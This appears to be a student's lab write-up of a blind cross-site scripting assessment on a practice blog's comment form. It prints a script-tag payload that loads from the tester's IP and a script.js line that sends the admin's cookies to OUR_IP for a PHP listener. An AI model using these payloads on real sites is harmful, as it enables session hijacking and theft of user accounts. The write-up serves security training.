We are performing a Web Application Penetration Testing task for a company that hired you, which just released their new `Security Blog`. In our Web Application Penetration Testing plan, we reached the part where you must test the web application against Cross-Site Scripting vulnerabilities (XSS).

Start the server below, make sure you are connected to the VPN, and access the `/assessment` directory on the server using the browser:


# Solution

target/assessment/index.php/aurthor/xss there I see
```
We are pleased to announce our new Security Blog, in which we will be posting posts and stories from various security fields. Please feel free to leave your ideas and feedback. (Note: comments must be approved by an admin, so submitting them may take a few seconds.)
```
I visited website and landed on a form. The form is getting submitted on backend and is handled by admin not us. So here we can try to use Blind XSS. 

I got four parameters to test against.
- `comment`
- `author`
- `email`
- `url` 
(LOOK AT name HTML ATTRIBUTE TO TEST AGAINST)


```
<script src="http://10.10.14.170:8080/url"></script>
```
![[Pasted image 20261122060322.png]]

Now I know that url field is indeed vulnerable and I can use different payload against it.
Let's try to grab the admin's cookie through it. For that I will setup php listener and script.js in /tmp/tmpserver
Then inside script.js i used 
```
new Image().src='http://OUR_IP/index.php?c='+document.cookie;
```

Basically script.js sends the request meanwhile the index.php receives it. 
![[Pasted image 20261122061032.png]]
